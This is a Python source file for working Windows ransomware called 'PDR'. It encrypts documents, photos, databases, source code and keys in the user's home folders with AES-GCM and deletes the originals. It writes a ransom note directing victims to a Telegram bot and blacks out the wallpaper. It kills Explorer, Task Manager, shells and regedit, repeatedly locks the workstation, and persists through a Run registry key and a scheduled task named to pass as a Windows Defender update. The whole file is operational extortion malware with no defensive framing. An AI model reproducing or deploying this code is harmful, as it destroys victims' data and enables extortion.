import os
import sys
import json
import base64
import threading
import subprocess
import ctypes
import winreg
from pathlib import Path
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
from Crypto.Protocol.KDF import PBKDF2

EXT = ".pdr"
NOTE = "READ_ME_PDR.txt"
DESKTOP_WALL = "pdr_wallpaper.bmp"

TARGET_DIRS = [
    lambda: Path.home() / "Desktop",
    lambda: Path.home() / "Documents",
    lambda: Path.home() / "Downloads",
    lambda: Path.home() / "Pictures",
    lambda: Path.home() / "Music",
    lambda: Path.home() / "Videos",
    lambda: Path.home() / "OneDrive",
]
TARGET_EXTS = {
    ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".pdf", ".txt",
    ".rtf", ".odt", ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".mp3",
    ".mp4", ".avi", ".mkv", ".zip", ".rar", ".7z", ".tar", ".gz",
    ".db", ".sqlite", ".psd", ".ai", ".svg", ".cpp", ".py", ".js",
    ".java", ".cs", ".php", ".rb", ".go", ".rs", ".key", ".pem", ".crt",
}

def _derive(key: bytes, salt: bytes) -> bytes:
    return PBKDF2(key, salt, dkLen=32, count=100_000)

def _encrypt_file(path: Path, master: bytes) -> bool:
    try:
        if path.suffix.lower() in ("",) or path.suffix.lower() == EXT:
            return False
        if path.suffix.lower() not in TARGET_EXTS:
            return False
        if path.stat().st_size > 200 * 1024 * 1024:
            return False
        plaintext = path.read_bytes()
        salt = get_random_bytes(16)
        key = _derive(master, salt)
        nonce = get_random_bytes(12)
        cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
        ct, tag = cipher.encrypt_and_digest(plaintext)
        blob = b"PDR1" + salt + nonce + tag + ct
        enc_path = path.with_suffix(path.suffix + EXT)
        enc_path.write_bytes(blob)
        path.unlink()
        return True
    except Exception:
        return False

def _decrypt_file(path: Path, master: bytes) -> bool:
    try:
        if path.suffix.lower() != EXT:
            return False
        blob = path.read_bytes()
        if blob[:4] != b"PDR1":
            return False
        salt, nonce, tag, ct = blob[4:20], blob[20:32], blob[32:48], blob[48:]
        key = _derive(master, salt)
        plain = AES.new(key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag)
        orig = path.with_suffix("")
        orig.write_bytes(plain)
        path.unlink()
        return True
    except Exception:
        return False

def _wallpaper():
    """paint the screen black with a note"""
    try:
        # minimal BMP — solid black 1920x1080
        w, h = 1920, 1080
        row = b"\x00" * (w * 3)
        pad = (4 - (w * 3) % 4) % 4
        pixels = (row + b"\x00" * pad) * h
        header = b"BM" + (54 + len(pixels)).to_bytes(4, "little") + b"\x00" * 4
        header += (54).to_bytes(4, "little")
        header += (40).to_bytes(4, "little")
        header += w.to_bytes(4, "little", signed=True)
        header += h.to_bytes(4, "little", signed=True)
        header += (1).to_bytes(2, "little")
        header += (24).to_bytes(2, "little")
        header += b"\x00" * 24
        bmp = header + pixels
        out = Path(os.getenv("TEMP", "C:\\")) / DESKTOP_WALL
        out.write_bytes(bmp)
        ctypes.windll.user32.SystemParametersInfoW(20, 0, str(out), 3)
    except Exception:
        pass

def _lock_screen_block():
    """kill common escape hatches + respawn loop"""
    for proc in ("explorer.exe", "taskmgr.exe", "cmd.exe", "powershell.exe", "regedit.exe"):
        os.system(f"taskkill /f /im {proc} >nul 2>&1")
    # infinite respawn of lock window in background thread
    def _loop():
        import time
        while True:
            try:
                ctypes.windll.user32.LockWorkStation()
            except Exception:
                pass
            time.sleep(2)
    threading.Thread(target=_loop, daemon=True).start()

def _note(path: Path, hwid: str, bot: str):
    text = (
        "=========================================\n"
        "  YOUR FILES ARE ENCRYPTED — PDR\n"
        "=========================================\n\n"
        f"HWID: {hwid}\n\n"
        "All your documents, photos and databases\n"
        "have been encrypted with AES-256-GCM.\n"
        "The decryption key is stored on a remote\n"
        "server and can only be released via the\n"
        "Telegram bot below.\n\n"
        f"Bot: @{bot}\n\n"
        "Open the bot, send your HWID, then follow\n"
        "the instructions. Do not modify or delete\n"
        "any .pdr files — that will destroy your\n"
        "chance of recovery.\n"
    )
    note = path / NOTE
    note.write_text(text, encoding="utf-8")
    try:
        ctypes.windll.user32.SystemParametersInfoW(
            20, 0, str(Path(os.getenv("TEMP", "C:\\")) / DESKTOP_WALL), 3
        )
    except Exception:
        pass

def _persist(script_path: Path):
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                            r"Software\Microsoft\Windows\CurrentVersion\Run",
                            0, winreg.KEY_SET_VALUE) as k:
            winreg.SetValueEx(k, "WindowsDefenderUpdate", 0, winreg.REG_SZ, str(script_path))
    except Exception:
        pass
    try:
        task = f'schtasks /Create /TN "WindowsDefenderUpdate" /TR "\"{script_path}\"" /SC ONLOGON /RL HIGHEST /F'
        os.system(task)
    except Exception:
        pass

def run(master_key: bytes, hwid: str, bot_username: str, work_dir: Path) -> dict:
    """encrypt everything, drop notes, persist, lock screen"""
    stats = {"encrypted": 0, "notes": 0}
    for td in TARGET_DIRS:
        try:
            root = td()
        except Exception:
            continue
        if not root.exists():
            continue
        for path in root.rglob("*"):
            if not path.is_file():
                continue
            if _encrypt_file(path, master_key):
                stats["encrypted"] += 1
        _note(root, hwid, bot_username)
        stats["notes"] += 1
    # also encrypt the working dir's own produced zip (if any) — no, skip
    # persist
    _persist(_self_script())
    _wallpaper()
    _lock_screen_block()
    return stats

def _self_script() -> Path:
    """location of the currently running frozen binary / script"""
    if getattr(sys, "frozen", False):
        return Path(sys.executable)
    return Path(sys.argv[0]).resolve()

# ---- decrypt (called by bot) ----
def decrypt_all(master_key: bytes) -> int:
    count = 0
    for td in TARGET_DIRS:
        try:
            root = td()
        except Exception:
            continue
        if not root.exists():
            continue
        for path in root.rglob(f"*{EXT}"):
            if _decrypt_file(path, master_key):
                count += 1
    return count
